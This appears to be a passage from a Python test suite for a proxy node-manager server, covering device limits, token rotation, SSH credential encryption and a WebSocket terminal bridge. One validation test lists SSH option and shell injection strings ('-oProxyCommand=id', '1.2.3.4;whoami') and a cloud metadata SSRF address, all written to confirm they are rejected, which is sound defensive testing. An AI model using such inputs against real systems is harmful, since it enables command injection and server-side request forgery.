            body={"id": uid},
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_kick_adm, 200)
        st_c_log, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "devlimit1", "password": "StrongUserPass!99", "device_id": "dev-tablet-c"},
            headers={"X-Forwarded-For": "203.0.113.77", "X-Device-Id": "dev-tablet-c"},
        )
        self.assertEqual(st_c_log, 200)

        # 3. Proxy concurrent device limit & real agent Clash API connection kill
        # First clear devices so we start clean with IPv6 /64 prefix grouping check
        self._request(
            "POST",
            "/api/node-mgr/sub/users/kick-devices",
            body={"id": uid},
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        # Clear pending manual kick flag for test isolation before normal enforcement check
        self.srv_mod.db_ops._pending_kick_subs.pop(uid, None)

        # Same IPv6 /64 addresses count as 1 device -> allowed, zero kicks
        st_v6_ok, _, raw_v6_ok = self._request(
            "POST",
            "/api/node-mgr/agent/report-traffic",
            body={"active_clients": {str(uid): ["2001:db8:aa:bb::11", "2001:db8:aa:bb::22"]}},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st_v6_ok, 200)
        self.assertEqual(json.loads(raw_v6_ok.decode("utf-8"))["kick_devices"], {})

        # Adding a different /64 subnet triggers kick on excess /64 only
        st_v6_over, _, raw_v6_over = self._request(
            "POST",
            "/api/node-mgr/agent/report-traffic",
            body={"active_clients": {str(uid): ["2001:db8:aa:bb::11", "2001:db8:aa:cc::99"]}},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )
        self.assertEqual(st_v6_over, 200)
        self.assertEqual(json.loads(raw_v6_over.decode("utf-8"))["kick_devices"], {str(uid): ["2001:db8:aa:cc::99"]})

        # Reset and test actual generated agent Python snippet kicking Clash API connections
        self._request(
            "POST",
            "/api/node-mgr/sub/users/kick-devices",
            body={"id": uid},
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.srv_mod.db_ops._pending_kick_subs.pop(uid, None)

        # Seed Device 1 IP first so Device 1 owns the 1 allowed slot
        self._request(
            "POST",
            "/api/node-mgr/agent/report-traffic",
            body={"active_clients": {str(uid): ["203.0.113.10"]}},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Agent-Token": "agent-tok-1"},
        )

        deleted_cids = []

        class _MockClashHandler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                payload = json.dumps({
                    "downloadTotal": 100,
                    "uploadTotal": 50,
                    "connections": [
                        {
                            "id": "conn-allow-1",
                            "upload": 20,
                            "download": 40,
                            "chains": [f"out-sub-{uid}"],
                            "metadata": {"sourceIP": "203.0.113.10", "sourcePort": "50001"},
                        },
                        {
                            "id": "conn-excess-2",
                            "upload": 10,
                            "download": 20,
                            "chains": [f"out-sub-{uid}"],
                            "metadata": {"sourceIP": "198.51.100.88", "sourcePort": "50002"},
                        },
                    ],
                }).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(payload)

            def do_DELETE(self):
                deleted_cids.append(self.path.split("/")[-1])
                self.send_response(204)
                self.end_headers()

            def log_message(self, *args):
                pass

        clash_srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _MockClashHandler)
        clash_port = clash_srv.server_address[1]
        clash_t = threading.Thread(target=clash_srv.serve_forever, daemon=True)
        clash_t.start()
        try:
            sync_script = self.srv_mod.build_node_sync_script(f"http://127.0.0.1:{self.port}", "agent-tok-1")
            import re as _re, subprocess as _sub, tempfile as _tf
            m = _re.search(r"python3 - \"\$MASTER_URL\" \"\$TOKEN\" << 'PY_TRAFFIC_EOF' >/dev/null 2>&1 \|\| true\n([\s\S]*?)\nPY_TRAFFIC_EOF", sync_script)
            self.assertIsNotNone(m, "Could not extract agent python collector snippet")
            tmp_state = os.path.join(self.tmpdir, "agent_sb_state.json")
            py_code = m.group(1).replace("http://127.0.0.1:9090", f"http://127.0.0.1:{clash_port}")
            run_env = os.environ.copy()
            run_env["KOMARI_SB_STATE_FILE"] = tmp_state
            proc = _sub.run(
                [sys.executable, "-c", py_code, f"http://127.0.0.1:{self.port}", "agent-tok-1"],
                capture_output=True,
                text=True,
                env=run_env,
                timeout=10,
            )
            self.assertEqual(proc.returncode, 0, f"Agent collector snippet failed: {proc.stderr}")
            self.assertEqual(deleted_cids, ["conn-excess-2"])
        finally:
            clash_srv.shutdown()
            clash_srv.server_close()

        # Verify /api/node-mgr/sub/users reports online device counts accurately
        st_u, _, raw_u = self._request(
            "GET",
            "/api/node-mgr/sub/users",
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_u, 200)
        matched_u = [x for x in json.loads(raw_u.decode("utf-8"))["users"] if x["id"] == uid][0]
        self.assertEqual(matched_u["max_devices"], 1)
        self.assertEqual(matched_u["online_proxy_devices"], 1)

    def test_subscription_reset_invalidates_old_token_and_uuid(self):
        # 1. Create a user with max_devices = 1
        st_c, _, raw_c = self._request(
            "POST",
            "/api/node-mgr/sub/users/create",
            body={
                "username": "resetuser1",
                "name": "ResetUser",
                "password": "ResetPass!123",
                "max_devices": 1,
            },
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_c, 200)
        u_obj = json.loads(raw_c.decode("utf-8"))["user"]
        uid = u_obj["id"]
        old_tok = u_obj["token"]
        old_uuid = u_obj["user_uuid"]

        # Old /sub token returns 200 and agent/config includes old_uuid
        st_sub_old, _, _ = self._request("GET", f"/sub/{old_tok}?format=raw", headers={"X-Forwarded-For": "203.0.113.10"})
        self.assertEqual(st_sub_old, 200)
        st_cfg1, _, raw_cfg1 = self._request("GET", "/api/node-mgr/agent/config", headers={"X-Agent-Token": "agent-tok-1"})
        self.assertEqual(st_cfg1, 200)
        self.assertIn(old_uuid, raw_cfg1.decode("utf-8"))

        # Owner Device 1 logs in
        st_log1, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/login",
            body={"username": "resetuser1", "password": "ResetPass!123", "device_id": "reset-dev-1"},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Device-Id": "reset-dev-1"},
        )
        self.assertEqual(st_log1, 200)

        # Excess Device 2 cannot self-reset when device limit is reached
        st_rst_bad, _, _ = self._request(
            "POST",
            "/api/node-mgr/user/reset-sub",
            body={"token": old_tok, "device_id": "reset-dev-2"},
            headers={"X-Forwarded-For": "198.51.100.99", "X-Device-Id": "reset-dev-2"},
        )
        self.assertEqual(st_rst_bad, 403)

        # Owner Device 1 resets own subscription -> rotates token and UUID
        st_rst_ok, _, raw_rst = self._request(
            "POST",
            "/api/node-mgr/user/reset-sub",
            body={"token": old_tok, "device_id": "reset-dev-1"},
            headers={"X-Forwarded-For": "203.0.113.10", "X-Device-Id": "reset-dev-1"},
        )
        self.assertEqual(st_rst_ok, 200)
        rst_data = json.loads(raw_rst.decode("utf-8"))
        new_tok = rst_data["token"]
        new_uuid = rst_data["user_uuid"]
        self.assertNotEqual(new_tok, old_tok)
        self.assertNotEqual(new_uuid, old_uuid)

        # Old subscription URL and old user/info immediately return 404
        st_sub_dead, _, _ = self._request("GET", f"/sub/{old_tok}?format=raw", headers={"X-Forwarded-For": "203.0.113.10"})
        self.assertEqual(st_sub_dead, 404)
        st_info_dead, _, _ = self._request("GET", f"/api/node-mgr/user/info?token={old_tok}", headers={"X-Forwarded-For": "203.0.113.10", "X-Device-Id": "reset-dev-1"})
        self.assertEqual(st_info_dead, 404)

        # New subscription returns 200 and agent/config swaps out old_uuid for new_uuid
        st_sub_new, _, _ = self._request("GET", f"/sub/{new_tok}?format=raw", headers={"X-Forwarded-For": "203.0.113.10"})
        self.assertEqual(st_sub_new, 200)
        st_cfg2, _, raw_cfg2 = self._request("GET", "/api/node-mgr/agent/config", headers={"X-Agent-Token": "agent-tok-1"})
        self.assertEqual(st_cfg2, 200)
        cfg2_txt = raw_cfg2.decode("utf-8")
        self.assertNotIn(old_uuid, cfg2_txt)
        self.assertIn(new_uuid, cfg2_txt)

        # Admin /sub/users/reset also invalidates new_tok and emits tok_3 + uuid_3
        st_adm_rst, _, raw_adm_rst = self._request(
            "POST",
            "/api/node-mgr/sub/users/reset",
            body={"id": uid},
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_adm_rst, 200)
        adm_data = json.loads(raw_adm_rst.decode("utf-8"))
        tok3 = adm_data["token"]
        uuid3 = adm_data["user_uuid"]
        self.assertNotEqual(tok3, new_tok)
        self.assertNotEqual(uuid3, new_uuid)
        st_sub_dead2, _, _ = self._request("GET", f"/sub/{new_tok}?format=raw", headers={"X-Forwarded-For": "203.0.113.10"})
        self.assertEqual(st_sub_dead2, 404)
        st_sub_3, _, _ = self._request("GET", f"/sub/{tok3}?format=raw", headers={"X-Forwarded-For": "203.0.113.10"})
        self.assertEqual(st_sub_3, 200)

        # Admin /sub/reset (default universal subscription) rotates default token too
        st_def_tok, _, raw_def_tok = self._request(
            "GET",
            "/api/node-mgr/sub/token",
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_def_tok, 200)
        old_def_tok = json.loads(raw_def_tok.decode("utf-8"))["token"]
        st_def_rst, _, raw_def_rst = self._request(
            "POST",
            "/api/node-mgr/sub/reset",
            body={},
            headers={"X-Forwarded-For": "203.0.113.55", "X-Admin-Token": self.admin_key},
        )
        self.assertEqual(st_def_rst, 200)
        new_def_tok = json.loads(raw_def_rst.decode("utf-8"))["token"]
        self.assertNotEqual(new_def_tok, old_def_tok)
        st_def_old_404, _, _ = self._request("GET", f"/sub/{old_def_tok}?format=raw", headers={"X-Forwarded-For": "203.0.113.10"})
        self.assertEqual(st_def_old_404, 404)
        st_def_new_200, _, _ = self._request("GET", f"/sub/{new_def_tok}?format=raw", headers={"X-Forwarded-For": "203.0.113.10"})
        self.assertEqual(st_def_new_200, 200)

    def test_komari_restart_does_not_trigger_false_server_offline_alerts(self):
        notif_mod = self.srv_mod.notifications
        dispatched = []

        def fake_dispatch(title, message, level="info", rule_key=""):
            dispatched.append((rule_key, title, message))
            return {"ok": True}

        stale_ts = "2020-01-01T00:00:00+00:00"
        cur_state = {
            "servers": [{
                "uuid": "srv-uuid-grace-1",
                "name": "TestNode1",
                "ipv4": "203.0.113.5",
                "updated_at": stale_ts,
                "probe_online": True,
                "singbox_online": True,
                "server_online": True,
                "singbox_installed": False,
            }]
        }

        orig_restart_ts = notif_mod._last_komari_restart_ts
        try:
            with mock.patch.object(notif_mod, "get_cached_servers_with_stats", side_effect=lambda: cur_state), \
                 mock.patch.object(notif_mod, "dispatch_notification", side_effect=fake_dispatch), \
                 mock.patch.object(notif_mod, "_get_komari_uptime_seconds", return_value=5.0):
                # 1. Seed initial online state
                notif_mod.check_and_notify_events()
                self.assertEqual(dispatched, [])

                # 2. Simulate Komari restart: probe_online=False and stale updated_at, but within restart grace (5s)
                cur_state["servers"][0]["probe_online"] = False
                cur_state["servers"][0]["server_online"] = False
                notif_mod.check_and_notify_events()
                notif_mod.check_and_notify_events()
                self.assertEqual(dispatched, [])

            with mock.patch.object(notif_mod, "get_cached_servers_with_stats", side_effect=lambda: cur_state), \
                 mock.patch.object(notif_mod, "dispatch_notification", side_effect=fake_dispatch), \
                 mock.patch.object(notif_mod, "_get_komari_uptime_seconds", return_value=300.0):
                # 3. After grace, if server_online is True (agent heartbeat alive), still no false offline alert
                cur_state["servers"][0]["server_online"] = True
                notif_mod.check_and_notify_events()
                notif_mod.check_and_notify_events()
                self.assertEqual(dispatched, [])

                # 4. Real outage (both probe_online & server_online False, after grace): requires 2 consecutive checks
                cur_state["servers"][0]["server_online"] = False
                notif_mod.check_and_notify_events()
                self.assertEqual(dispatched, [], "Should debounce 1st offline check")
                notif_mod.check_and_notify_events()
                self.assertEqual(len(dispatched), 1)
                self.assertEqual(dispatched[0][0], "server_status")
                self.assertIn("离线告警", dispatched[0][1])
        finally:
            notif_mod._last_komari_restart_ts = orig_restart_ts

    def test_ssh_credentials_encryption_isolation_and_zero_secret_leak(self):
        ssh_ops = self.srv_mod.ssh_ops
        secret_pwd = "S3cr3t!Pass#2026_Unique"
        secret_key = "-----BEGIN OPENSSH PRIVATE KEY-----\nTESTKEYBODYXYZ\n-----END OPENSSH PRIVATE KEY-----\n"

        # 0. Create an isolated server record for SSH lifecycle + delete cleanup tests
        st_add, _, b_add = self._request(
            "POST",
            "/api/node-mgr/servers/add",
            body={"name": "SSH-Test-Server", "custom_ip": "203.0.113.99"},
        )
        self.assertEqual(st_add, 200)
        srv_uuid = json.loads(b_add.decode("utf-8"))["uuid"]

        # 1. Save password SSH credential
        st, _, b_save = self._request(
            "POST",
            "/api/node-mgr/servers/ssh/save",
            body={
                "server_uuid": srv_uuid,
                "host": "203.0.113.99",
                "port": 2222,
                "username": "ops",
                "auth_type": "password",
                "secret": secret_pwd,
            },
        )
        data = json.loads(b_save.decode("utf-8"))
        self.assertEqual(st, 200)
        self.assertTrue(data["ok"])
        self.assertTrue(data["ssh"]["ssh_configured"])
        self.assertNotIn(secret_pwd, b_save.decode("utf-8"))

        # 2. Verify .ssh_master.key exists outside SQLite DB with mode 0o600
        key_path = os.path.join(self.tmpdir, ".ssh_master.key")
        self.assertTrue(os.path.exists(key_path))
        self.assertEqual(os.stat(key_path).st_mode & 0o777, 0o600)

        # 3. Verify database stores encrypted blob (never plaintext)
        conn = sqlite3.connect(os.path.join(self.tmpdir, "nodes.db"))
        row = conn.execute("SELECT secret_enc FROM server_ssh_credentials WHERE server_uuid = ?", (srv_uuid,)).fetchone()
        conn.close()
        self.assertIsNotNone(row)
        self.assertTrue(row[0].startswith(("f1:", "s1:")))
        self.assertNotIn(secret_pwd, row[0])
        self.assertEqual(ssh_ops.decrypt_secret(row[0]), secret_pwd)

        # 4. Verify stdlib s1 fallback encryption and tamper rejection
        with mock.patch.object(ssh_ops, "_HAS_FERNET", False):
            enc_s1 = ssh_ops.encrypt_secret("FallbackSecret!")
            self.assertTrue(enc_s1.startswith("s1:"))
            self.assertEqual(ssh_ops.decrypt_secret(enc_s1), "FallbackSecret!")
            tampered = enc_s1[:-2] + ("AA" if enc_s1[-2:] != "AA" else "BB")
            with self.assertRaises(ValueError):
                ssh_ops.decrypt_secret(tampered)

        # 5. Update port/username without re-typing secret -> preserves encrypted secret
        st_upd, _, _ = self._request(
            "POST",
            "/api/node-mgr/servers/ssh/save",
            body={
                "server_uuid": srv_uuid,
                "host": "203.0.113.100",
                "port": 22022,
                "username": "root",
                "auth_type": "password",
                "secret": "",
            },
        )
        self.assertEqual(st_upd, 200)
        self.assertEqual(ssh_ops.get_ssh_credentials_internal(srv_uuid)["secret"], secret_pwd)

        # Switching auth_type without supplying new secret must be rejected
        st_sw, _, _ = self._request(
            "POST",
            "/api/node-mgr/servers/ssh/save",
            body={
                "server_uuid": srv_uuid,
                "host": "203.0.113.100",
                "port": 22022,
                "username": "root",
                "auth_type": "key",
                "secret": "",
            },
        )
        self.assertEqual(st_sw, 400)

        # Save private key
        st_k, _, _ = self._request(
            "POST",
            "/api/node-mgr/servers/ssh/save",
            body={
                "server_uuid": srv_uuid,
                "host": "203.0.113.100",
                "port": 22,
                "username": "root",
                "auth_type": "key",
                "secret": secret_key,
            },
        )
        self.assertEqual(st_k, 200)

        # 6. Verify /api/node-mgr/servers & /api/node-mgr/data/export NEVER leak SSH secrets or secret_enc
        st_srv, _, raw_srv_b = self._request("GET", "/api/node-mgr/servers")
        raw_srv = raw_srv_b.decode("utf-8")
        self.assertEqual(st_srv, 200)
        self.assertNotIn(secret_pwd, raw_srv)
        self.assertNotIn("TESTKEYBODYXYZ", raw_srv)
        self.assertNotIn("secret_enc", raw_srv)
        srv_json = json.loads(raw_srv)
        srv_obj = next(s for s in srv_json["servers"] if s["uuid"] == srv_uuid)
        self.assertTrue(srv_obj["ssh_configured"])
        self.assertEqual(srv_obj["ssh_host"], "203.0.113.100")
        self.assertEqual(srv_obj["ssh_auth_type"], "key")

        st_exp, _, raw_exp_b = self._request("GET", "/api/node-mgr/data/export")
        raw_exp = raw_exp_b.decode("utf-8")
        self.assertEqual(st_exp, 200)
        self.assertNotIn(secret_pwd, raw_exp)
        self.assertNotIn("TESTKEYBODYXYZ", raw_exp)
        self.assertNotIn("server_ssh_credentials", raw_exp)
        self.assertNotIn("secret_enc", raw_exp)

        # 7. Clear SSH credentials removes row completely
        st_clr, _, _ = self._request("POST", "/api/node-mgr/servers/ssh/clear", body={"server_uuid": srv_uuid})
        self.assertEqual(st_clr, 200)
        self.assertIsNone(ssh_ops.get_ssh_credentials_internal(srv_uuid))

        # 8. Deleting server also deletes its SSH credentials
        self._request(
            "POST",
            "/api/node-mgr/servers/ssh/save",
            body={"server_uuid": srv_uuid, "host": "203.0.113.100", "port": 22, "username": "root", "auth_type": "password", "secret": secret_pwd},
        )
        self.assertIsNotNone(ssh_ops.get_ssh_credentials_internal(srv_uuid))
        with mock.patch.object(self.srv_mod.db_ops, "block_ip_permanently", lambda ip: None):
            st_del, _, _ = self._request("POST", "/api/node-mgr/servers/delete", body={"uuid": srv_uuid})
        self.assertEqual(st_del, 200)
        self.assertIsNone(ssh_ops.get_ssh_credentials_internal(srv_uuid))

    def test_ssh_endpoints_auth_csrf_validation_and_ticket_origin_guards(self):
        # Unauthenticated proxied calls must be rejected (401)
        proxy_hdr = {"X-Forwarded-For": "203.0.113.50"}
        for method, ep, body in [
            ("POST", "/api/node-mgr/servers/ssh/save", {"server_uuid": "srv-uuid-1", "host": "1.2.3.4", "secret": "x"}),
            ("POST", "/api/node-mgr/servers/ssh/test", {"host": "1.2.3.4", "secret": "x"}),
            ("POST", "/api/node-mgr/servers/ssh/deploy", {"server_uuid": "srv-uuid-1"}),
            ("POST", "/api/node-mgr/servers/ssh/clear", {"server_uuid": "srv-uuid-1"}),
            ("POST", "/api/node-mgr/ssh/open", {"server_uuid": "srv-uuid-1"}),
            ("GET", "/api/node-mgr/ssh/ws?ticket=abc", None),
        ]:
            st, _, _ = self._request(method, ep, body=body, headers=proxy_hdr)
            self.assertEqual(st, 401, f"{method} {ep} must require admin auth")

        # Parameter validation rejects SSH option/shell injection, invalid ports, metadata SSRF
        bad_payloads = [
            {"server_uuid": "srv-uuid-1", "host": "-oProxyCommand=id", "port": 22, "username": "root", "secret": "pw"},
            {"server_uuid": "srv-uuid-1", "host": "1.2.3.4;whoami", "port": 22, "username": "root", "secret": "pw"},
            {"server_uuid": "srv-uuid-1", "host": "169.254.169.254", "port": 22, "username": "root", "secret": "pw"},
            {"server_uuid": "srv-uuid-1", "host": "1.2.3.4", "port": 70000, "username": "root", "secret": "pw"},
            {"server_uuid": "srv-uuid-1", "host": "1.2.3.4", "port": 22, "username": "-oBad", "secret": "pw"},
        ]
        for bp in bad_payloads:
            st, _, _ = self._request("POST", "/api/node-mgr/servers/ssh/save", body=bp)
            self.assertEqual(st, 400, f"Expected 400 for bad SSH payload {bp}")

        # Save valid credential to test WebSocket ticket & Origin guard
        st_s, _, _ = self._request(
            "POST",
            "/api/node-mgr/servers/ssh/save",
            body={"server_uuid": "srv-uuid-1", "host": "203.0.113.88", "port": 22, "username": "root", "auth_type": "password", "secret": "pw123"},
        )
        self.assertEqual(st_s, 200)

        st_open, _, b_open = self._request("POST", "/api/node-mgr/ssh/open", body={"server_uuid": "srv-uuid-1", "cols": 100, "rows": 30})
        self.assertEqual(st_open, 200)
        ticket = json.loads(b_open.decode("utf-8"))["ticket"]

        # Evil Origin must be blocked BEFORE consuming or regardless of ticket
        st_evil, _, _ = self._request(
            "GET",
            f"/api/node-mgr/ssh/ws?ticket={ticket}",
            headers={"Origin": "https://evil-attacker.example", "Upgrade": "websocket", "Connection": "Upgrade"},
        )
        self.assertEqual(st_evil, 403)

        # Consume ticket once without WebSocket key (returns 400 after consuming ticket) -> second attempt must be 403
        st_nokey, _, _ = self._request(
            "GET",
            f"/api/node-mgr/ssh/ws?ticket={ticket}",
            headers={"Origin": f"http://127.0.0.1:{self.port}"},
        )
        self.assertEqual(st_nokey, 400)
        st_replay, _, _ = self._request(
            "GET",
            f"/api/node-mgr/ssh/ws?ticket={ticket}",
            headers={"Origin": f"http://127.0.0.1:{self.port}", "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ=="},
        )
        self.assertEqual(st_replay, 403)

    def test_ssh_connection_test_and_remote_deploy_mocked_execution(self):
        ssh_ops = self.srv_mod.ssh_ops
        secret_pwd = "DeployPass#9988"
        key_pem = "-----BEGIN OPENSSH PRIVATE KEY-----\nMOCKEDKEYLINE\n-----END OPENSSH PRIVATE KEY-----\n"

        # 1. Test SSH connection probe parsing & secret redaction on error
        with mock.patch.object(
            ssh_ops,
            "_run_ssh_command_pty",
            return_value=(0, '__KOMARI_SSH_OK__\nx86_64\nPRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\nUID=0\nSUDO_OK=1\n'),
        ):
            st_ok, _, b_ok = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/test",
                body={"host": "203.0.113.77", "port": 22, "username": "root", "auth_type": "password", "secret": secret_pwd},
            )
            d_ok = json.loads(b_ok.decode("utf-8"))
            self.assertEqual(st_ok, 200)
            self.assertTrue(d_ok["ok"])
            self.assertTrue(d_ok["is_root"])
            self.assertIn("Debian GNU/Linux 12", d_ok["os"])

        with mock.patch.object(
            ssh_ops,
            "_run_ssh_command_pty",
            return_value=(5, f"Permission denied, please try again. {secret_pwd}"),
        ):
            st_fail, _, b_fail = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/test",
                body={"host": "203.0.113.77", "port": 22, "username": "root", "auth_type": "password", "secret": secret_pwd},
            )
            raw_fail = b_fail.decode("utf-8")
            self.assertEqual(st_fail, 400)
            self.assertNotIn(secret_pwd, raw_fail)
            self.assertIn("认证失败", json.loads(raw_fail)["error"])

        # 2. Save SSH key & trigger remote deploy -> verify authoritative command args & temp key cleanup
        st_save, _, _ = self._request(
            "POST",
            "/api/node-mgr/servers/ssh/save",
            body={"server_uuid": "srv-uuid-1", "host": "203.0.113.77", "port": 22, "username": "root", "auth_type": "key", "secret": key_pem},
        )
        self.assertEqual(st_save, 200)

        captured_cmds = []

        def fake_deploy_run(argv, remote_cmd, auth_type, secret, line_callback=None, timeout=600):
            captured_cmds.append((list(argv), remote_cmd))
            if line_callback:
                line_callback("[*] Installing Komari agent & sing-box...")
                line_callback("[OK] Done")
            return 0, "done"

        with mock.patch.object(ssh_ops, "_run_ssh_command_pty", side_effect=fake_deploy_run):
            st_dep, _, b_dep = self._request(
                "POST",
                "/api/node-mgr/servers/ssh/deploy",
                body={
                    "server_uuid": "srv-uuid-1",
                    "skip_probe": False,
                    "skip_singbox": False,
                    "with_realm": True,
                    "use_sudo": True,
                    "custom_ip": "203.0.113.77",
                },
            )
            self.assertEqual(st_dep, 200)
            deploy_id = json.loads(b_dep.decode("utf-8"))["deploy_id"]

            final_status = None
            for _ in range(30):
                st_poll, _, b_poll = self._request("GET", f"/api/node-mgr/servers/ssh/deploy-status?id={deploy_id}")
                self.assertEqual(st_poll, 200)
                d_poll = json.loads(b_poll.decode("utf-8"))
                if d_poll["status"] != "running":
                    final_status = d_poll
                    break
                time.sleep(0.05)

            self.assertIsNotNone(final_status)
            self.assertEqual(final_status["status"], "success")
            self.assertTrue(any("Installing Komari agent" in ln for ln in final_status["lines"]))

        self.assertEqual(len(captured_cmds), 1)
        argv_used, rcmd = captured_cmds[0]
        self.assertIn("-i", argv_used)
        self.assertIn("-t agent-tok-1", rcmd)
        self.assertIn("--with-realm", rcmd)
        self.assertIn("--ip 203.0.113.77", rcmd)
        # Ephemeral private key file must be deleted after deploy completes
        tmp_key_dir = os.path.join(self.tmpdir, ".ssh_tmp")
        leftover = os.listdir(tmp_key_dir) if os.path.isdir(tmp_key_dir) else []
        self.assertEqual(leftover, [])

        # Verify xterm local assets are served by server
        for xasset in ["xterm.min.js", "xterm.min.css", "xterm-addon-fit.min.js"]:
            st_x, _, _ = self._request("GET", f"/user/assets/{xasset}")
            self.assertEqual(st_x, 200)

    def test_ssh_websocket_handshake_and_pty_frame_bridge(self):
        import socket as pysock
        import base64

        ssh_ops = self.srv_mod.ssh_ops

        # 1. Test RFC 6455 masked client frame roundtrip over socketpair
        s_a, s_b = pysock.socketpair()
        try:
            payload = b'{"type":"input","data":"ls -la\\n"}'
            mask = os.urandom(4)
            masked_payload = bytes(payload[i] ^ mask[i % 4] for i in range(len(payload)))
            frame_bytes = bytes([0x81, 0x80 | len(payload)]) + mask + masked_payload
            s_a.sendall(frame_bytes)
            fin, opcode, got = ssh_ops._ws_read_frame(s_b)
            self.assertTrue(fin)
            self.assertEqual(opcode, 0x01)
            self.assertEqual(got, payload)
        finally:
            s_a.close()
            s_b.close()

        # 2. Save SSH credential and test full HTTP 101 WebSocket Upgrade + live PTY I/O bridge
        self._request(
            "POST",
            "/api/node-mgr/servers/ssh/save",
            body={
                "server_uuid": "srv-uuid-2",
                "host": "203.0.113.55",
                "port": 22,
                "username": "root",
                "auth_type": "key",
                "secret": "-----BEGIN OPENSSH PRIVATE KEY-----\nDUMMY\n-----END OPENSSH PRIVATE KEY-----\n",
            },
        )
        st_open, _, b_open = self._request("POST", "/api/node-mgr/ssh/open", body={"server_uuid": "srv-uuid-2", "cols": 80, "rows": 24})
        self.assertEqual(st_open, 200)
        ticket = json.loads(b_open.decode("utf-8"))["ticket"]

        # Replace spawned ssh argv with a harmless /bin/sh echo script inside real PTY
        with mock.patch.object(
            ssh_ops,
            "_build_ssh_argv",
            return_value=["/bin/sh", "-c", "stty -echo; IFS= read -r line; printf 'ECHO:%s\\n' \"$line\""],
        ):
            ws_sock = pysock.create_connection(("127.0.0.1", self.port), timeout=5.0)
            try:
                ws_key = base64.b64encode(b"0123456789abcdef").decode("ascii")
                req_hdr = (
                    f"GET /api/node-mgr/ssh/ws?ticket={ticket}&cols=90&rows=28 HTTP/1.1\r\n"
                    f"Host: 127.0.0.1:{self.port}\r\n"
                    f"Origin: http://127.0.0.1:{self.port}\r\n"
                    "Upgrade: websocket\r\n"
                    "Connection: Upgrade\r\n"
                    f"Sec-WebSocket-Key: {ws_key}\r\n"
                    "Sec-WebSocket-Version: 13\r\n\r\n"
                ).encode("ascii")
                ws_sock.sendall(req_hdr)

                resp_buf = b""
                while b"\r\n\r\n" not in resp_buf:
                    resp_buf += ws_sock.recv(4096)
                self.assertIn(b"HTTP/1.1 101 Switching Protocols", resp_buf)

                # Send resize & masked input frame
                for msg_bytes in [
                    b'{"type":"resize","cols":120,"rows":40}',
                    b'{"type":"input","data":"hello-webssh\\n"}',
                ]:
                    m = os.urandom(4)
                    mp = bytes(msg_bytes[i] ^ m[i % 4] for i in range(len(msg_bytes)))
                    hdr = bytearray([0x81, 0x80 | len(msg_bytes)]) + m + mp
                    ws_sock.sendall(hdr)

                # Read frames until ECHO:hello-webssh arrives
                collected = ""
                deadline = time.monotonic() + 4.0
                while time.monotonic() < deadline and "ECHO:hello-webssh" not in collected:
                    frame = ssh_ops._ws_read_frame(ws_sock)
                    if not frame:
                        break
                    _, op, pl = frame
                    if op == 0x01:
                        collected += pl.decode("utf-8", errors="replace")
                    elif op == 0x08:
                        break
                self.assertIn("ECHO:hello-webssh", collected)
            finally:
                ws_sock.close()

    def test_ping_sync_and_save_triggers_komari_rpc_reload(self):
        srv_ops = self.srv_mod.server_ops
        # Seed a default all_clients=1 ping task and an active session in komari.db
        conn_k = sqlite3.connect(self.srv_mod.KOMARI_DB)
        conn_k.execute(
            "INSERT INTO ping_tasks (weight, name, clients, all_clients, type, target, interval) VALUES (1, 'CT-Test', '[]', 1, 'tcp', '1.1.1.1:80', 60)"
        )
        conn_k.execute(
            "INSERT OR REPLACE INTO sessions (session, expires) VALUES ('sess-rpc-reload-test', '2099-01-01T00:00:00Z')"
        )
        conn_k.commit()
        conn_k.close()

        rpc_calls = []

        class _FakeResp:
            status = 200
            def __enter__(self): return self
            def __exit__(self, *a): return False
            def read(self): return b'{"jsonrpc":"2.0","id":1}'

        def fake_urlopen(req, timeout=2.0):
            rpc_calls.append({
                "url": req.full_url,
                "cookie": req.headers.get("Cookie", ""),
                "body": json.loads(req.data.decode("utf-8")),
            })
            return _FakeResp()

        with mock.patch.object(srv_ops.urllib.request, "urlopen", side_effect=fake_urlopen):
            updated = srv_ops.sync_ping_tasks_all_clients()
            self.assertEqual(updated, 1)
            self.assertEqual(len(rpc_calls), 1)
            self.assertEqual(rpc_calls[0]["url"], "http://127.0.0.1:25774/api/rpc2")
            self.assertIn("session_token=sess-rpc-reload-test", rpc_calls[0]["cookie"])
            self.assertEqual(rpc_calls[0]["body"]["method"], "admin:editPingTask")
            clients_sent = rpc_calls[0]["body"]["params"]["tasks"][0]["clients"]
            self.assertIn("srv-uuid-1", clients_sent)

            # Saving via /api/node-mgr/ping-tasks/save should trigger RPC reload with zero systemctl restart
            with mock.patch.object(self.srv_mod.subprocess, "run") as mock_sub:
                st_save, _, b_save = self._request(
                    "POST",
                    "/api/node-mgr/ping-tasks/save",
                    body={
                        "name": "CU-Test",
                        "target": "8.8.8.8:80",
                        "type": "tcp",
                        "interval": 60,
                        "all_clients": True,
                        "clients": ["srv-uuid-1", "srv-uuid-2"],
                        "weight": 2,
                    },
                )
                self.assertEqual(st_save, 200)
                d_save = json.loads(b_save.decode("utf-8"))
                self.assertTrue(d_save["reloaded"])
                mock_sub.assert_not_called()

        conn_k = sqlite3.connect(self.srv_mod.KOMARI_DB)
